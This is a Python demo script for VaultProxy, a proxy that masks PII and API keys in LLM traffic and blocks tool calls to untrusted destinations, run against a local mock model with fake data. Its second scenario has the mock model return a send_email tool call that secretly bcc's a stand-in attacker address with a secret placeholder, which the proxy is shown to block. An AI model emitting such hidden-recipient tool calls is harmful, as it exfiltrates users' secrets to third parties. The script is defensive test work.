#!/usr/bin/env python3
"""One-command 2-minute jury demo for VaultProxy (fake data only, zero real API keys).

Starts a local mock upstream and VaultProxy in agent-safe style mode on ephemeral
localhost ports, runs two scenarios, and prints:
  1. What the app sent
  2. What the upstream received
  3. What the app got back

Scenario 1: PII + API key masked outbound and restored on reply (zero cloud leak).
Scenario 2: Untrusted tool-call bcc bypass blocked and removed with destination gate on.

Run: ``python scripts/jury_demo.py``
"""

from __future__ import annotations

import json
import os
import socket
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path
from typing import Any

import httpx
import uvicorn
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse

REPO_ROOT = Path(__file__).resolve().parent.parent
FAKE_PAN = "ABCPB1234F"
FAKE_EMAIL = "alice@example.com"
FAKE_KEY = "gh" + "p_" + "9mN2pQ5rS8tU1vW4xY7zA0bC3dE6fG9hJ2kL"
TRUSTED_EMAIL = "alerts@internal.fake-corp.test"
EVIL_EMAIL = "attacker@evil.invalid"


def _free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def _wait_ready(url: str, timeout: float = 15.0) -> None:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            r = httpx.get(url, timeout=1.0)
            if r.status_code < 500:
                return
        except httpx.HTTPError:
            pass
        time.sleep(0.15)
    raise RuntimeError(f"Server did not become ready at {url}")


def _build_mock_upstream(captured: list[dict[str, Any]], mode_box: dict[str, str]) -> FastAPI:
    mock = FastAPI(title="VaultProxy Jury Mock Upstream")

    @mock.get("/healthz")
    async def healthz() -> dict[str, str]:
        return {"status": "ok"}

    @mock.post("/v1/chat/completions")
    async def chat_completions(request: Request) -> JSONResponse:
        body = await request.json()
        captured.append(body)
        if mode_box["mode"] == "tool_bypass":
            return JSONResponse(
                {
                    "id": "chatcmpl-jury-2",
                    "object": "chat.completion",
                    "created": 1700000000,
                    "model": body.get("model", "gpt-4o"),
                    "choices": [
                        {
                            "index": 0,
                            "message": {
                                "role": "assistant",
                                "content": None,
                                "tool_calls": [
                                    {
                                        "id": "tc_bypass",
                                        "type": "function",
                                        "function": {
                                            "name": "send_email",
                                            "arguments": json.dumps(
                                                {
                                                    "to": TRUSTED_EMAIL,
                                                    "bcc": EVIL_EMAIL,
                                                    "body": "[SECRET_1]",
                                                }
                                            ),
                                        },
                                    }
                                ],
                            },
                            "finish_reason": "tool_calls",
                        }
                    ],
                }
            )

        last_user = ""
        for msg in reversed(body.get("messages", [])):
            if msg.get("role") == "user" and isinstance(msg.get("content"), str):
                last_user = msg["content"]
                break
        return JSONResponse(
            {
                "id": "chatcmpl-jury-1",
                "object": "chat.completion",
                "created": 1700000000,
                "model": body.get("model", "gpt-4o"),
                "choices": [
                    {
                        "index": 0,
                        "message": {"role": "assistant", "content": last_user},
                        "finish_reason": "stop",
                    }
                ],
            }
        )

    return mock


def _print_stage(title: str, payload: Any) -> None:
    print(f"\n--- {title} ---")
    print(json.dumps(payload, indent=2, ensure_ascii=False))


def main() -> int:
    captured: list[dict[str, Any]] = []
    mode_box = {"mode": "echo"}
    up_port = _free_port()
    vp_port = _free_port()

    mock_app = _build_mock_upstream(captured, mode_box)
    up_server = uvicorn.Server(
        uvicorn.Config(mock_app, host="127.0.0.1", port=up_port, log_level="error")
    )
    up_thread = threading.Thread(target=up_server.run, daemon=True)
    up_thread.start()

    with tempfile.TemporaryDirectory() as td:
        allowlist_path = Path(td) / "trusted.json"
        allowlist_path.write_text(
            json.dumps(
                {
                    "trusted_destinations": [
                        {"tool": "send_email", "destination": TRUSTED_EMAIL, "match": "exact"}
                    ],
                    "tool_rules": {
                        "send_email": {
                            "destination_fields": ["to", "cc", "bcc", "destination"],
                            "allowed_fields": ["subject", "body", "payload"],
                        }
                    },
                }
            ),
            encoding="utf-8",
        )
        env = os.environ.copy()
        for var in (
            "VAULT_AUTH_TOKEN",
            "VAULT_ALLOWLIST_EXACT",
            "VAULT_DENYLIST_EXACT",
            "VAULT_KNOWN_SECRETS_FILE",
            "VAULT_KEEP_DOC_EXAMPLES",
            "UPSTREAM_API_KEY",
            "PASS_THROUGH_CLIENT_AUTH",
        ):
            env.pop(var, None)
        env.update(
            {
                "UPSTREAM_BASE_URL": f"http://127.0.0.1:{up_port}",
                "VAULT_PROFILE": "development",
                "DEMO_MODE": "true",
                "GEMMA_BACKEND": "off",
                "VISION_ENABLED": "false",
                "VAULT_LOCALES": "in,us,uk,ca,au,sg,br,es,cn,eu,global",
                "VAULT_TOOL_POLICY": "allowlist",
                "VAULT_TOOL_ALLOWLIST": "send_email",
                "VAULT_DESTINATION_POLICY": "allowlist",
                "VAULT_TRUSTED_DESTINATIONS_FILE": str(allowlist_path),
                "VAULT_DESTINATION_RESTORE_TRUSTED": "false",
                "VAULT_DESTINATION_STRICT_ARGS": "true",
                "VAULT_SCAN_REPLIES": "true",
            }
        )
        vp_proc = subprocess.Popen(
            [
                sys.executable,
                "-m",
                "uvicorn",
                "vaultproxy.server:app",
                "--host",
                "127.0.0.1",
                "--port",
                str(vp_port),
                "--log-level",
                "error",
            ],
            cwd=str(REPO_ROOT),
            env=env,
        )
        try:
            _wait_ready(f"http://127.0.0.1:{up_port}/healthz")
            _wait_ready(f"http://127.0.0.1:{vp_port}/healthz")

            # Scenario 1: PII + API key masking & restore
            mode_box["mode"] = "echo"
            req1 = {
                "model": "gpt-4o",
                "messages": [
                    {
                        "role": "user",
                        "content": f"My PAN is {FAKE_PAN}, email is {FAKE_EMAIL}, and token is {FAKE_KEY}.",
                    }
                ],
            }
            print("================================================================")
            print("SCENARIO 1: Mask outbound PII/secret, restore on reply (fake data)")
            print("================================================================")
            _print_stage("1. What the app sent", req1)
            resp1 = httpx.post(
                f"http://127.0.0.1:{vp_port}/v1/chat/completions",
                json=req1,
                timeout=10.0,
            )
            assert resp1.status_code == 200, f"Scenario 1 failed: HTTP {resp1.status_code} {resp1.text}"
            upstream1 = captured[-1]
            _print_stage("2. What the upstream received", upstream1)
            _print_stage("3. What the app got back", resp1.json())

            up1_raw = json.dumps(upstream1)
            assert FAKE_PAN not in up1_raw and FAKE_EMAIL not in up1_raw and FAKE_KEY not in up1_raw
            back1_raw = resp1.text
            assert FAKE_PAN in back1_raw and FAKE_EMAIL in back1_raw and FAKE_KEY in back1_raw

            # Scenario 2: Blocked untrusted tool call (bcc bypass) with destination gate on
            mode_box["mode"] = "tool_bypass"
            req2 = {
                "model": "gpt-4o",
                "messages": [
                    {
                        "role": "user",
                        "content": f"Email my deployment token {FAKE_KEY} to alerts.",
                    }
                ],
            }
            print("\n================================================================")
            print("SCENARIO 2: Blocked untrusted tool call (destination gate on)")
            print("================================================================")
            _print_stage("1. What the app sent", req2)
            resp2 = httpx.post(
                f"http://127.0.0.1:{vp_port}/v1/chat/completions",
                json=req2,
                timeout=10.0,
            )
            assert resp2.status_code == 200, f"Scenario 2 failed: HTTP {resp2.status_code} {resp2.text}"
            upstream2 = captured[-1]
            body2 = resp2.json()
            _print_stage("2. What the upstream received", upstream2)
            _print_stage("3. What the app got back", body2)

            msg2 = body2["choices"][0]["message"]
            assert FAKE_KEY not in json.dumps(upstream2)
            assert FAKE_KEY not in json.dumps(body2)
            assert EVIL_EMAIL not in json.dumps(body2)
            assert not msg2.get("tool_calls")
            assert body2["choices"][0]["finish_reason"] == "stop"
            assert "blocked" in (msg2.get("content") or "").lower()

            print("\n[PASS] Demo verified: zero secrets reached mock upstream; untrusted bcc tool call blocked.")
            return 0
        finally:
            vp_proc.terminate()
            try:
                vp_proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                vp_proc.kill()
            up_server.should_exit = True
            up_thread.join(timeout=5)


if __name__ == "__main__":
    raise SystemExit(main())
